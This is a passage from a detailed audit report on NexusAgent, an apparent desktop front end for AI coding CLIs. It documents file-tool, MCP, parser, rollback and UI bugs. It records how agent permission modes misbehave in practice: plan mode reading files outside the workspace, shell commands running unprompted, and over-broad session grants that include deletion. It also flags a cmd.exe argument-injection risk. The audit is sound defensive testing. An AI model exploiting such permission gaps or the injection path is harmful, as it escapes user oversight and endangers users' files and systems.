   - `LeftSidebar.tsx:155` (`selectThread`) and `:186` (`deleteThread`) buttons have **no `disabled={isStreaming}`**. Store actions `selectThread` (`:910`), `deleteThread` (`:945`), `clearActiveThread` (`:1633` region), `selectWorkspaceFolder` (`:669`), `clearWorkspace` (`:710`) do not abort `activeAbortController`. Deleting or switching away from a running thread leaves the agent continuing to edit workspace files in the background with its streaming target message gone or hidden.
3. **Unsequenced fire-and-forget persistence writes & state bloat [SOURCE]:**
   - `persistThreads` serializes **all** threads into one JSON value (`threads_v1`) and calls `void writePersistedValue(...)` with no write queue/mutex. Each write does `store.set` + `store.save()` (`storage.ts`) → overlapping async saves can complete out of order and overwrite newer state with an older snapshot. `localStorage` fallback quota errors are swallowed.
   - State bloat: `detectedFiles` stores full `originalContent` and `currentContent` per modified file (up to ~250 KB × 2 × 12 per message) plus full attachment text on messages → `nexus-agent-state.json` grows rapidly over normal sessions.
4. **Dirty Monaco inspector edits silently lost on thread/workspace switch [SOURCE]:**
   - Unsaved-changes guard `window.confirm('You have unsaved edits in the inspector...')` exists **only** in `openFileInInspector` (`useAppStore.ts:765`). `selectThread`, `selectWorkspaceFolder`, and closing/replacing inspector do not check `inspector.isDirty` → user edits typed into Monaco are lost without warning. Also `saveInspectorFile` (`:856-884`) writes disk but does not mark corresponding `fileEditStatuses` accepted (card still says pending).


## 2.11 Filesystem Tool Edge Cases [EXECUTED Rust tests + Vitest + SOURCE]

1. **UTF-16 text files rejected as binary — directly impacts shipped Windows users [EXECUTED Rust test]:**
   - `read_workspace_file_safe` (`lib.rs:292`) rejects any file containing a NUL byte (`bytes.contains(&0)`).
   - Windows PowerShell 5.1's default redirection (`command > out.txt`) writes **UTF-16LE** (contains `0x00` after every ASCII character).
   - Executed test: wrote UTF-16LE PowerShell-style output and ASCII-UTF-16LE files → both returned `Err("Binary file cannot be read as text: ...")` (`ZZ_UTF16` in `/tmp/zz_audit_cargo_test.log`). Since **Windows is the only shipped OS**, any file or log produced via PowerShell redirection (or UTF-16 config files) cannot be read by `read_file` or the editor.
2. **`delete_file` cannot delete binary files [EXECUTED Vitest]:**
   - `agentTools.ts:589` pre-reads target content via `readWorkspaceFileByRelative` (which calls `read_workspace_file_safe`) before deleting → NUL-byte binary files fail pre-read and cannot be deleted by the tool even with permission.
3. **`run_command` file modifications are invisible to diff review and rollback [SOURCE]:**
   - `agentTools.ts:638-644` returns `{content, isError}` with **no `modifiedFiles` tracking**. If the agent formats code (`prettier --write`), runs a generator, `sed -i`, or a Python script that edits files, none of those appear in `FILES MODIFIED BY AGENT TOOLS` cards (direct API mode) and **Rollback this turn does not restore them**. Only git-backed CLI runs detect them via git status (and only in git repos, capped at 12 — Section 3.4).
4. **File tree depth cap & inconsistent `list_files` [SOURCE]:**
   - `tauriBridge.ts:79` scans workspace with `maxDepth: 5`. Files deeper than 5 directories from root never appear in the file tree, `@file` autocomplete, `list_files` root results, or system-prompt tree summary (common in Java/Maven monorepos `src/main/java/com/company/app/...`). Model can still `list_files(path="subdir")` one level at a time (`listDirectoryChildren`, non-recursive) or `read_file` a known path.
   - `list_files` (`agentTools.ts:520-534`) is non-recursive when `path` is given but recursive-flattened (mixing directory paths and file paths, consuming `maxResults`) when `path` is omitted — inconsistent behavior.
   - `walk_search` skips all dot-directories except `.github` (`agent_tools.rs:120-122`) — so `.vscode/`, `.agents/`, `.claude/`, `.codex/` config files are invisible to `search_files`.

## 2.12 MCP (Model Context Protocol) Subsystem [SOURCE + EXECUTED Vitest]

- **Working core (credit):** stdio JSON-RPC client with initialize handshake, paginated `tools/list`, `tools/call`, process-group cleanup (`mcp_client.rs`), per-workspace session cache key (`canonical_workspace_key` + `session_key` at `mcp_client.rs:20-42` — v0.2.1 cross-workspace session leak fixed), `configure_command` wraps `.cmd`/`.bat` on Windows via `cmd /C` (`cli_runner.rs:266-270`) and `resolve_binary` uses `PATHEXT` (`cli_runner.rs:148`) so `npx` MCP commands resolve on Windows (Windows spawn execution not run locally).
- **Transport limited to stdio only:** `lib.rs:192` hardcodes `"mcpTransportSupported": true` even though remote HTTP/SSE MCP transports are unsupported (README line 63 admits stdio-only, but the capability flag name implies general MCP support — and **no UI component reads `mcpTransportSupported`** anyway, grep verified).
- **Risk classification crude [SOURCE]:** `permissions.ts:162` classifies **every** MCP tool as `risk = 'command'`; `mcp_client.rs` does not read MCP `annotations.readOnlyHint`.
  - In `plan` mode: **all** MCP tools denied (`evaluatePermission('plan','command') = 'deny'`), even read-only docs/search MCP servers.
  - In default `auto_edit`: every MCP tool requires clicking Allow on each call unless user picks **Always allow session** — and that grant key is `mcp:${mcpServerId}` (`agentTools.ts:182`), which authorizes **all tools from that server for the session** (`describeGrantScope` `permissions.ts:204-206`), including destructive tools on the same server.
- **Grant scope overreach on built-in writes [SOURCE]:** `grantKeyForTool` (`agentTools.ts:183`) maps all `'write'` risk tools (`write_file`, `apply_patch`, `delete_file`) to shared key `'workspace:write'`. Clicking **"Always allow session"** on `"all file edits in this workspace (this session)"` (`permissions.ts:209`) silently also auto-authorizes **`delete_file`** (deletions are never mentioned in the label).
- **Unbounded base64 MCP image results [EXECUTED Vitest]:** Text results are clipped to 24 KB, but MCP image blocks (`mcpBridge.ts:41-43`) push raw `block.data` base64 strings into `ToolResultMessage.images` with **no size or count cap** → a single MCP image tool call can inject multi-megabyte base64 into subsequent LLM request bodies and memory. Vitest confirmed multi-MB payload passes through uncapped.
- **MCP config passed to only 1 of 7 CLIs [SOURCE]:** Only `claude` receives `--mcp-config` (`cli_runner.rs:1308`); Codex, Antigravity, OpenCode, Copilot, CodeBuddy, Cline CLI runs ignore all MCP servers configured in Nexus Settings. README line 63 admits this for Codex/Antigravity, but UI doesn't warn users when running MCP-enabled prompts on the other 5 CLI wrappers.

---


# Section 3 — Subscription CLI Wrappers (All 7 Audited)

**Versions tested [EXECUTED] (real official binaries obtained from npm registry `https://registry.npmjs.org`, run with isolated temp `HOME`/`USERPROFILE`/`CODEX_HOME` so user state untouched):**
- `claude` **2.1.358** (`@anthropic-ai/claude-code`, native Linux binary — wrapper `.bin/claude` postinstall skipped by npm 12 policy, native binary runs cleanly)
- `codex` **0.180.0** (`@openai/codex`)
- `opencode` **1.19.6** (`opencode-ai`, native binary `opencode-linux-x64/bin/opencode`)
- `copilot` **1.0.129** (`@github/copilot`)
- `cline` **3.0.77** (`cline`, native ELF `@cline/cli-linux-x64/bin/cline`)
- `codebuddy` **preinstalled real binary** on machine (`codebuddy` / `cbc`)
- `agy` (**Antigravity**) — **NOT available** → `[UNVERIFIED]`.

**Cross-cutting architectural fact — Nexus cannot mediate CLI permission prompts [SOURCE]:**
`ApprovalModal` / `requestApproval` in the Zustand store is **only** called by `executeAgentTool` (Direct API native tools). CLI runs call `adapter.sendMessage` → `executeCliStream` → Rust `run_agent_cli` and only pass command-line flags / env vars. Rust has **no `control_request` / `can_use_tool` protocol handler**, writes stdin once (or never) and **closes stdin immediately** (`cli_runner.rs:1447` `stdin.shutdown()`). For small prompts on non-`.cmd` hosts, Claude's stdin is `Stdio::null()` (`force_stdin` false for `claude`/`copilot` ≤ 8,000 bytes, `cli_runner.rs:1292-1294`, `resolve_use_stdin` `:653` returns `requested || prompt_len > 8000` → `false`). Therefore **any CLI decision to "ask the user" in non-interactive print mode hits closed/null stdin and auto-denies or errors**. Yet Settings shows identical labels to Direct API for all 4 modes: `"Plan (read-only)"`, `"Ask before edits"`, `"Auto-edit (ask for shell)"`, `"Full auto (no prompts)"` (`permissions.ts:6-11`).



## 3.1 Per-Provider Results Matrix

Legend: **A** = [EXECUTED] against real CLI binary with fake local model server (for Claude/CodeBuddy/OpenCode/Cline workaround) or real CLI flag run (for Codex/Copilot). Flag-only results noted. All entries without an execution mark are `[SOURCE]` or `[UNVERIFIED]`.

| Provider | Launch / stream | `plan` | `ask` (label "Ask before edits") | `auto_edit` (label "Auto-edit (ask for shell)") | `full_auto` (label "Full auto (no prompts)") | Resume / Login |
|---|---|---|---|---|---|---|
| **Claude Code** (`2.1.358`) | **Works [EXECUTED]** vs fake Anthropic SSE server via `ANTHROPIC_BASE_URL`. Passes `-p <prompt>` in argv for ≤8 KB prompts (`cli_runner.rs:695-710`); note Settings UI `defaultCmd` (`SettingsModal.tsx:56`) says `(prompt via stdin)` — inaccurate on non-Windows small prompts (stdin used only >8 KB or `.cmd`). | Flag `--permission-mode plan` valid. Tested: `Read` `/etc/hostname` **succeeded outside workspace** (Plan is not read-confined to workspace). Bash write denied by server-side classifier (`result` had `subtype:"success"` **but `is_error:true`**, rc=1 — note: classifier error observed with custom local `ANTHROPIC_BASE_URL`; behavior with real Anthropic endpoint classifier is `[UNVERIFIED]`). | **Never asks — auto-denies [EXECUTED]:** `Write` and `Bash` redirect both produced `system` `permission_denied`, files not written, `result.is_error:false` rc=0. Flag is `--permission-mode default` (accepted alias for `manual` in 2.1.358 — **not** a syntax error; do not report as invalid). | **Label false in BOTH directions [EXECUTED]:** `Bash` `echo ... > marker.txt` and `touch` **executed without asking** (`marker_created=True`); `Bash` `curl ... -o ...` **auto-denied** (`permission_denied`). | Maps to `bypassPermissions` (`:516`). On Linux **as root** real binary refused: `--dangerously-skip-permissions cannot be used with root/sudo privileges` (environment-specific; non-root Windows behavior `[UNVERIFIED]`). | Stale-session retry (`--resume` fallback) **broken in real stream-json** (`cli_runner.rs:1135-1138` requires `!saw_stdout`, but Claude emits error results on **stdout** → `saw_stdout=true` → no retry). Failed resume id never cleared in store. **`Login` fixed & verified:** runs `claude auth login` (`cli_runner.rs:98`), real `claude auth login --help` **rc=0**. |
| **Codex CLI** (`0.180.0`) | **BROKEN 100% non-resume [EXECUTED]:** rc=2 `unexpected argument '-a' found` on both variants, all modes (Section P0-2). Also verified via native `run_agent_cli` IPC (`exitCode:2, usedFallback:true`). | Fails on `-a never`? (`plan` maps `-s read-only` + `-a` — `-a` rejected before mode matters) → rc=2 [EXECUTED]. | Fails (`-a on-request` invalid on `codex exec`) → rc=2 [EXECUTED]. Even if fixed, headless `codex exec` with closed stdin cannot prompt a Nexus modal. | Fails (`-a never` invalid on `codex exec`) → rc=2 [EXECUTED]. | Fails (`-a never` invalid on `codex exec`) → rc=2 [EXECUTED]. | `codex exec resume` args parse (reached `no rollout found for thread id`, rc=1 [EXECUTED]) using deprecated `-c` flags; stale recovery never retries (Section P0-2). Parser maps transient `{"type":"error","message":"Reconnecting..."}` notices to fatal error chunks and joins `agent_message` items with no separator (Section 3.2). `codex login` valid (`--help` rc=0). |
| **Cline** (`3.0.77`) | **BROKEN by default [EXECUTED]:** `cline --json ...` with prompt piped to stdin rejected rc=1, no fallback (`usedFallback:false` in native IPC). Works only with custom `{{prompt}}` workaround [EXECUTED]. | With `--plan --auto-approve false` (plan flag itself valid per `--help`, tested via custom-args run / flag help). | `ask` → `--auto-approve false` (`:613`): tools **rejected**, `"requires approval in a TTY session"` [EXECUTED via `{{prompt}}` workaround]. | `auto_edit` → **also** `--auto-approve false` (`:613`) → identical to `ask`, file edits/tools **rejected** headless [EXECUTED]. | `--auto-approve true`: `touch` **executed** (`marker=True`) [EXECUTED]. | Resume explicitly disabled (`provider != "cline"` at `cli_runner.rs:1339` — Cline is stateless every turn). Parser leaks raw JSON into chat and emits false error on rc=0 (P0-3). `login_args` is `["auth"]` (`:141`) — bare `cline auth` opens auth group help/prompt; `cline auth --help` valid, exact interactive auth subcommand flow `[UNVERIFIED]`. |
| **GitHub Copilot CLI** (`1.0.129`) | `plan`/`ask`/`auto_edit` flags parse (reached auth check in unauth env, rc=1 `No authentication information found` [EXECUTED subprocess & IPC]). Live model loop not tested (no Copilot auth token) → `[UNVERIFIED]`. | `--deny-tool write edit shell` (`:578-583`): hard-denies edits & shell (no asking). | **Identical to `plan`** (`:578-583`) — hard-denies all edits and shell, contradicting `"Ask before edits"`. Official help: non-interactive `-p` cannot ask. | `--deny-tool shell` (`:589-590`) — hard-denies shell despite label `"ask for shell"`; passes `--allow-tool write --allow-tool edit` (note `edit` is not a documented rule kind in `copilot help permissions`). | **BROKEN 100% [EXECUTED]:** non-existent `--yes` in both variants → rc=1 (native IPC `usedFallback:true`). | `--resume` and `copilot login` flags verified in `--help` (`copilot login --help` rc=0). Stale resume never retries fresh (`should_retry_without_resume` claude-only). Windows `cmd /C` argv injection risk — Section 3.3. |
| **CodeBuddy** (`codebuddy` real binary) | **Works [EXECUTED]** vs fake OpenAI `/chat/completions` server using `CODEBUDDY_BASE_URL` (CodeBuddy respects `CODEBUDDY_BASE_URL`, **not** `ANTHROPIC_BASE_URL`). Runs `-p ... --input-format stream-json --output-format stream-json` with NDJSON user event on stdin. | Bash `touch` denied [EXECUTED]. | `--permission-mode default` → Bash **auto-denied** with `"permission prompts are not available in non-interactive mode"`, rc=0, marker not created [EXECUTED]. (Write tool separately not tested — not claimed.) | `--permission-mode acceptEdits` → Bash **also auto-denied** in CodeBuddy's non-interactive engine (`"permission prompts are not available..."`), marker not created [EXECUTED]. Contrast with Claude `acceptEdits` which ran `touch` — same flag, different engine behavior. | `--dangerously-skip-permissions` → `touch` **executed** (`marker=True`, rc=0 even as root) [EXECUTED]. Official `--help` says **"Bypass permission prompts (HIGH/CRITICAL still ask)"** → high/critical-risk tools still ask and fail/stall with closed stdin → `"Full auto (no prompts)"` not guaranteed [help-documented]. | `--resume` passed. **`Login` UX gap:** `login_args: &[]` (`cli_runner.rs:128`) → clicking `Login / Authenticate` opens bare `codebuddy` TUI without typing `/login` (auth hint says user must then run `/login` manually). Reuses `handleClaudeJsonLine` (`codebuddyCli.ts:33-35`) → tool results/denials hidden from chat (only `[Tool]` lines in thinking). |
| **OpenCode** (`1.19.6`) | **Works [EXECUTED]** via `OPENCODE_CONFIG_CONTENT` fake OpenAI-compatible provider. Unlike Cline, **OpenCode DOES read prompt from piped stdin** with `['run','--format','json']` (rc=0). `--auto`, `--format json`, `-s`, `opencode auth login` all valid flags [EXECUTED `--help`/runs]. Events observed: `step_start, tool_use, step_finish, text` (no raw JSON leak observed in these runs). | `OPENCODE_PERMISSION` sets `edit:deny, bash:deny, webfetch:deny` → OpenCode removed `bash`/`write`/`edit` from tool list (`glob, grep, read, skill, task, todowrite` offered). Model calling `bash` produced `part.tool: "invalid"` with error in `state.input.error` — parser shows `[Tool] invalid` only and **drops error detail** (`opencodeCli.ts:120-128`) [EXECUTED]. | `bash` `touch` **auto-rejected without prompt**, rc=0: stderr `! permission requested: bash (...); auto-rejecting`, tool `state.error: "The user rejected permission to use this specific tool call."` [EXECUTED]. `part.state.error` dropped by parser; stderr goes only into collapsed thinking. `edit` ask not separately executed. | Same as `ask` for `bash`: **auto-rejected without prompt** [EXECUTED] — `"Auto-edit (ask for shell)"` label false. | `full_auto` OpenCode mapping: flags verified (`OPENCODE_PERMISSION` allow), live full-auto model run not separately executed in batch → `[SOURCE]` mapping, not claimed tested live. | `-s` resume flag valid; stale session never retried fresh (claude-only retry) `[SOURCE]`. `opencodeCli.ts:169-172` surfaces unknown JSON envelopes as chat text (`[SOURCE]` latent risk on other OpenCode versions, not observed in 1.19.6 runs). |

### Antigravity (`agy`) — Entire Provider [UNVERIFIED]
- The `agy` binary could not be obtained in this environment (not on npm registry as public standard package; no binary installed).
- Verified **in source only**: `default_bin` is now `"agy"` with fallback alias `"antigravity"` (`cli_runner.rs:109,249` — fixes v0.2.1's wrong-binary-name bug in code); passes `--input-format stream-json --output-format stream-json --mode <...>` via NDJSON on stdin; permission args include `--mode accept-edits`/`default` and `--dangerously-skip-permissions`; resume uses `--conversation <id>`; `login_args: ["login"]` (`cli_runner.rs:110`). **None of these flags or the login subcommand were verified against a real `agy` executable.**
- Parser `antigravityCli.ts:121-126`: unknown valid JSON objects without `event` or string `text` are **silently dropped** (unlike OpenCode which surfaces them) `[SOURCE]`.

## 3.2 CLI Output Parsers & Error-Reporting Bugs [EXECUTED Vitest + SOURCE]

1. **Specific CLI error reasons overwritten on non-zero exit:** `cliBridge.ts:267-276` on `result.exitCode !== 0` emits `` `${cliKey} exited with code ${exitCode}.\n${stderrTail}` `` and store replaces `m.error` (`useAppStore.ts` chunk error handler).
   - Example proven in Claude tests: real failure reason was in stdout `result` (`is_error:true`, e.g. credit/permission/model error with `stderr` empty) → user sees only `` `claude` exited with code 1. `` with no cause. For Cline, clean JSON error is replaced by raw JSON stderr tail appended to exit-code text.
2. **Codex transient retry notices treated as fatal errors [EXECUTED Vitest + real Codex stdout]:**
   - Real `codex exec --json` output during API connection issues emits `{"type":"error","message":"Reconnecting... 2/5 ..."}` events while retrying, before possibly succeeding and exiting **0**.
   - `codexCli.ts:98-105` maps every `type === 'error'` to `{type:'error'}`; store sets `m.error` permanently.
   - Consequences: if Codex recovers and finishes normally, message **still displays a red error banner** and is **excluded from all future conversation history** (`filter(... && !m.error)` at `useAppStore.ts:1276,1339`).
   - If exit code is non-zero, `cliBridge.ts:275` overwrites the message with bare exit code + tracing stderr tail.
3. **Codex assistant paragraphs glued together [EXECUTED Vitest]:**
   - `codexCli.ts:57-60`: every `item.completed` of type `agent_message` calls `onChunk({type:'text', delta: item.text})` with no `\n` or paragraph separator. Codex emits multiple `agent_message` items around tool calls. Vitest proved `'First paragraph ends'` + `'Second paragraph starts'` renders as `'First paragraph endsSecond paragraph starts'`.
   - `codexCli.ts` handles only `agent_message`, `reasoning`, `command_execution`, `file_change`, `mcp_tool_call` item types — other item types (e.g., `web_search`, `collab_tool_call`) dropped silently `[SOURCE]`.
4. **Claude / CodeBuddy permission denials and tool results hidden from main chat [EXECUTED in real CLI streams + SOURCE]:**
   - `claudeCli.ts` includes `'system'` and `'user'` in `knownInternalTypes` (`:195,210`) → `system` `permission_denied` events and `user` `tool_result` envelopes produce no visible chat/tool status — user only sees collapsed `[Tool] Name {...}` thinking lines truncated to ~220 chars (`:162-164`), with no indication a write was denied except the model's prose. (Executed in Claude `ask` tests where files were denied yet stream looked like normal rc=0 success.)
   - Claude partial text streaming works (`stream_event` `text_delta` handled at `claudeCli.ts:118-128` — fixes v0.2.1 P0-9), but tool calls appear only when complete `assistant` envelopes arrive (not `input_json_delta` partial streaming — minor latency note).

## 3.3 Windows-Specific CLI Hazards [SOURCE — needs Windows host to execute]

1. **Copilot prompt on Windows `copilot.cmd` always passed via `cmd /C` argv — metacharacter & length risk, and error hint lies:**
   - `resolve_use_stdin` hardcodes `"copilot" => false` (`cli_runner.rs:652`) **regardless of `force_stdin`**. Even for `.cmd` wrappers where `force_stdin` is true (`:1292-1293`), `resolve_use_stdin` receives `requested` and returns `false` for copilot. Copilot also puts prompt in `-p <prompt>` (`build_default_variants` non-stdin branch).
   - `configure_command` (`cli_runner.rs:262-271`) wraps `.cmd`/`.bat` as `Command::new("cmd").arg("/C").arg(binary).args(args)`.
   - Verified against installed Rust std source (`sys/process/windows.rs:294-320`): Rust's special batch-file argument escaping (`make_bat_command_line`) triggers **only** when `self.program` ends in `.bat`/`.cmd`. Here `self.program` is `"cmd"`, so plain MSVCRT quoting is used and **`cmd.exe` still interprets metacharacters** inside the reconstructed command line. Prompts containing `&`, `|`, `^`, `%` risk `cmd.exe` command splitting/execution; prompts over ~32 KB hit Windows `CreateProcess` command-line limits.
   - **Contradictory error hint:** `cli_runner.rs:1285` rejects custom `{{prompt}}` on `.cmd` wrappers with message: *"Omit {{prompt}} so the prompt is piped via stdin."* For **Copilot**, following that exact advice still results in prompt passed via `-p` argv (because `resolve_use_stdin('copilot')` is `false`), never stdin! And default Copilot path never pipes prompt via stdin.
2. **Other Windows `.cmd` wrappers:** default invocations for Claude/Codex/CodeBuddy/etc. set `force_stdin` true when `is_cmd_wrapper` (`:1292-1293`), and `resolve_use_stdin` honors `requested` for them → prompt piped via stdin safely (good design for non-Copilot). Custom args with `{{prompt}}` on `.cmd` are rejected (`:1280-1290`) — good injection guard.

## 3.4 CLI Modified-File Tracking & Rollback Limits [EXECUTED Rust tests]

Temporary `cargo test` module exercised real `cli_runner` internals (all restored afterwards):

1. **Random 12-file cap on `detectedFiles` → arbitrary subset reviewable/rollbackable:**
   - `MAX_MODIFIED_RESULTS = 12` (`cli_runner.rs:19`). Collection iterates a `HashMap` (randomized order per process) and breaks when `results.len() >= 12` (`:1058`), **sorting only after breaking**. Remaining modified files are omitted from `detectedFiles`; `rollbackTurn` and per-file Revert iterate **only** `detectedFiles` (`useAppStore.ts` rollback targets).
   - Executed `ZZ_CAP` 4 runs on a repo with **20 modified files**: each run returned `count=12, truncated_flag=true` with **8 files missing**, and `first3` differed across runs (`["f00.txt","f03.txt","f04.txt"]`, `["f00.txt","f01.txt","f02.txt"]`, `["f02.txt","f03.txt","f04.txt"]`).
   - Truncation notice is only a `thinking` text line (`cli_runner.rs:1679` `"Showing the first 12 modified files..."`), not a structured banner; rollback success toast still says `"Rolled back N file(s) from this turn"` with no persistent indication 8+ files were left modified on disk.
2. **Already-dirty files beyond 30 never snapshotted → silently disappear from review:**
   - `MAX_DIRTY_SNAPSHOT_FILES = 30` (`cli_runner.rs:18,971`): pre-run contents snapshotted for a random 30 keys of `HashMap` (`.keys().take(30)`). Pre-existing dirty files beyond 30 that the CLI further modifies are skipped (`:1035-1037`).
   - Executed `ZZ_DIRTY30`: 35 pre-dirty files → only 30 snapshotted; CLI modified all 35 → `detected=12, truncated=true` and multiple pre-dirty modified files permanently absent (`d00, d02, d03, d05...` missing).
3. **Non-`-z` porcelain parsing mangles non-ASCII and arrow-containing filenames:**
   - `parse_porcelain_line` (`cli_runner.rs:913-930`) parses `git status --porcelain -uall` without `-z`, using `trim_matches('"')` and `split_once(" -> ")`.
   - Executed `ZZ_PORCELAIN` on real git repo:
     - File literally named `a -> b.txt` → raw `?? "a -> b.txt"` → parsed path **`"b.txt"`** (wrong!).
     - File named `é.txt` → raw `?? "\303\251.txt"` → parsed path **`"/303/251.txt"`** (C-octal escapes mangled!).
     - Result: `ZZ_PORCELAIN collect_modified_files paths = [], truncated=false` — both modified files completely missed.
4. **Non-git workspaces have zero diff review / rollback for CLI runs:**
   - `take_workspace_snapshot` returns `None` when `git status` fails (`cli_runner.rs:967-969`), `collect_modified_files` returns empty.
   - Executed `ZZ_NON_GIT`: `before_snapshot_is_none=true, detected_count=0`. CLI wrappers still edit files in non-git folders, but user gets **no diff cards, no Revert, no Rollback** (only an `info` chunk noting git is unavailable).
5. **Duplicate/conflicting cards & status semantics on CLI turns:**
   - `AGENTIC_SYSTEM_PROMPT` is also passed as `baseSystemPrompt` to CLI runs on non-resume turns (`useAppStore.ts:1242-1246`, `cliBridge.ts:144-146` includes system prompt) → CLI models can be told to emit `<file_edit>` blocks **while Nexus also creates git-backed `detectedFiles` cards**, producing two overlapping sets of review cards on the same files.
   - `acceptFileEdit` for non-CLI `<file_edit>` overwrites disk (`useAppStore.ts:1951` region), and non-CLI `rejectFileEdit` only marks status without touching disk (Section 2.6).
6. **CLI fallback silently drops resume and custom args:**
   - `using_resume` computed as `idx == 0 && ...` (`cli_runner.rs:1338-1339`) → if variant 0 fails on flag error and retries variant 1, session resume is **silently dropped**, losing conversation continuity with no notice to user.
   - Custom args fallback on flag error discards user `argsOverride` entirely in favor of default variants — silent config override.

---

# Section 4 — Interface Cleanliness & Responsiveness (Question 4)

**Overall verdict:** Visually, NexusAgent is the strongest part of the project — a clean 3-pane dark/light desktop layout with good typography hierarchy, restrained borders, clear empty states, and genuinely fast local interactions. Functionally, responsiveness is mixed: rendering and cancellation are fast, but review cards, Monaco inspector state, rollback semantics, and thread switching fall out of sync with what is actually on disk.

## 4.1 What Feels Clean & Responsive [EXECUTED native]

- Window layout fits cleanly at default 1360×860 and minimum 960×620 (`docScrollW=960`, `docScrollH=620` at min size — no horizontal or page-level scrollbar bleed).
- Left sidebar groups Local Subscription CLIs, `Threads (n)` / `Workspace` tabs, and `CLI Paths & Settings` cleanly; header shows breadcrumb thread title, workspace chip, model, mode badge, settings/theme toggles.
- Streaming text updates arrive progressively in real time (measured token count curve matching 40 ms server chunks; 40 ms batching in store `useAppStore.ts` plus memoized `MessageItem` keeps updates cheap).
- Stop/cancel is immediate and truthful (`stop_cancel` settled in 608 ms, HTTP request aborted server-side).
- Live HTML Artifact Preview works inside an opaque-origin `sandbox="allow-scripts"` iframe (`artifact://` protocol, no `srcDoc`), separated cleanly by Preview/Source tabs and copy button (`ArtifactPreview.tsx`).
- Theme toggle switches dark ↔ light CSS variables cleanly.
- Zero runtime console errors captured during full native E2E (`console_errors: []`).

## 4.2 Concrete UI/UX Defects (User-Facing Impact)

| Finding | Proof & location | User impact |
|---|---|---|
| **Stale diff + live `Apply` button in right drawer after turn rollback** | [EXECUTED native screenshot + SOURCE `useAppStore.ts:1734-1819` missing inspector update] | User rolls back a turn, sees `Reverted` / `Turn rolled back` on card, then clicks orange `Apply` in right drawer and silently re-applies stale content. |
| **Accept then Reject leaves model code on disk while badge says Reverted/Rejected** | [EXECUTED Vitest `ACCEPT_THEN_INSPECTOR_REJECT`, `useAppStore.ts:2063-2064`, `CodeDiffInspector.tsx:100-110`] | Trust-destroying: UI badge contradicts disk contents on non-CLI `<file_edit>` cards. Inspector `X` button clickable even after `Kept`. |
| **Deleted agent files cannot be Reverted or Rolled back; toast blames user edits** | [EXECUTED Vitest, `useAppStore.ts:1764-1767,2031` + toast `:1817`] | Deletions are effectively permanent via UI unless user uses external git manually. |
| **"Accept all" writes invisible/unrendered `<file_edit>` blocks to disk** | [EXECUTED Node parser proof, `useAppStore.ts:1824` + `parser.ts:246` vs `MessageItem.tsx:108`] | User sees plain markdown (no diff card) but clicking batch Accept writes modified file content to repo. |
| **`*** Add File` splicing reported as normal `+1/-0` patch card** | [EXECUTED native E2E `agentTools.ts:298-301`] | Silent merge into existing files looks like a clean successful patch. |
| **`InlineDiffCard` shows no diff lines** | [SOURCE `InlineDiffCard.tsx:53-147`] | Name & README promise inline diffs; requires clicking `View Diff` and waiting for 2.9 MB Monaco chunk to load for every review. |
| **2.89 MB Monaco chunk stalls first `View Diff` on cold cache** | [EXECUTED build sizes, `vite.config.ts:34`] | Initial JS 860 kB is moderate; Monaco diff chunk is 2.89 MB (753 kB gz) plus ~80 language chunks, warning suppressed by `chunkSizeWarningLimit: 4000`. Local disk load is fast on SSD (~0.2–0.4s observed opening drawer), but payload is bloated because full Monaco `monaco-editor` + all Monarch languages bundled. |
| **No concurrent threads; global `isStreaming` lock** | [SOURCE `useAppStore.ts:147-149,996`] | Starting a run in one thread blocks sending in all other threads; switching threads while streaming is allowed and confuses context. |
| **Thread delete / switch / workspace change allowed mid-stream without abort** | [EXECUTED source check `LeftSidebar.tsx:155,186` no `disabled={isStreaming}`; store actions don't abort] | Background agent keeps editing files while user believes context switched or stopped. |
| **Unsaved Monaco edits lost on thread/workspace switch; `window.confirm` on open** | [SOURCE `useAppStore.ts:765,910`] | Dirty inspector edits silently discarded when switching threads; inconsistent native browser `window.confirm` popup used in 2 places (`useAppStore.ts:765`, `SettingsModal.tsx:443`) despite commit `dd0f7ec` claiming `"no window.confirm"`. |
| **Stale `"Not Found"` badge flash during CLI detection** | [SOURCE `CliStatusPanel.tsx:65` `item.installed ? 'Installed' : 'Not Found'` ignores `isDetectingClis` (`:17` only spins refresh icon)] | Every startup / `Re-detect` flashes `"Not Found"` on installed CLIs until `detect_cli_tools` returns. |
| **Modals lack focus trap and initial focus; popovers lack ARIA roles** | [SOURCE grep: `SettingsModal.tsx:148-155` & `ApprovalModal.tsx:12-17` handle Escape only; zero `.focus()` calls in either modal; `aria-expanded` in components only on `ThinkingBlock.tsx:18`] | Keyboard Tab focus can escape behind `aria-modal="true"` dialogs; screen readers get incomplete expanded/menu semantics on model/mode popovers. Approval modal opens on tool risk decisions where keyboard-only users may not land on Allow/Deny. |
| **No global keyboard shortcuts** | [SOURCE grep keydown listeners: only modal Escape and textarea/popover `onKeyDown`] | No Ctrl/Cmd+N new thread, Ctrl/Cmd+K command palette, Ctrl/Cmd+Shift+S stop, etc. Peers (Codex/Claude/VS Code-class IDEs) rely heavily on keyboard workflows. |
| **Unreadable/off-brand crash fallback screen** | [SOURCE `ErrorBoundary.tsx:25,33` hardcoded `#171715` dark bg + `bg-indigo-500` blue button] | In light theme a crash renders an off-brand dark screen with a generic Tailwind indigo button (accent everywhere else is `#d97757`). |
| **Claude brand look-alike + wrong monogram ("M" for NexusAgent)** | [EXECUTED visual inspection of `src-tauri/icons/128x128.png` and `public/nexus-icon.svg:4`; used in `TitleBar.tsx:47`, `CenterPane.tsx:84`, `index.html:7`] | Icon path `M36 92V36L64 68L92 36V92` draws an **"M"** shape with orange dot, used as the actual app icon and titlebar logo for an app named **N**exusAgent. Combined with `#d97757` terracotta accent (`index.css:27`, icon stroke), `#faf9f5` warm cream (`index.css:49`), and `Newsreader` serif (`index.css:5`) — Anthropic Claude's signature palette and serif — brand identity is confusing and unoriginal. |

**Note on screenshot artifact not reported as a bug:** In one native screenshot (`05_settings_1360_dark.png`), the artifact iframe appeared bright and unblurred outside `modalRect.right` and showed faintly behind the modal. I checked source: backdrop is `fixed inset-0 z-50 ... bg-black/60 backdrop-blur-[2px]` (`SettingsModal.tsx:457`) and panel background is opaque `#1f1f1c` (`--bg-elevated`). This is a **WebKitGTK software-GL compositor tile/screenshot artifact under Xvfb `LIBGL_ALWAYS_SOFTWARE=1`**, not a CSS z-index defect — deliberately excluded from defect counts.

---



# Section 5 — AI Slop Assessment (Question 3)

**Verdict: Yes — strong, systematic evidence of AI-generated sprint code merged rapidly with self-referential tests, unverified flags, and unpruned scaffolding.** This is not about code formatting (formatting is clean); it is about semantic drift between what the text/UI/tests claim and what executes.

| Slop category | Concrete verified evidence (all re-verified on `3e94d29`) |
|---|---|
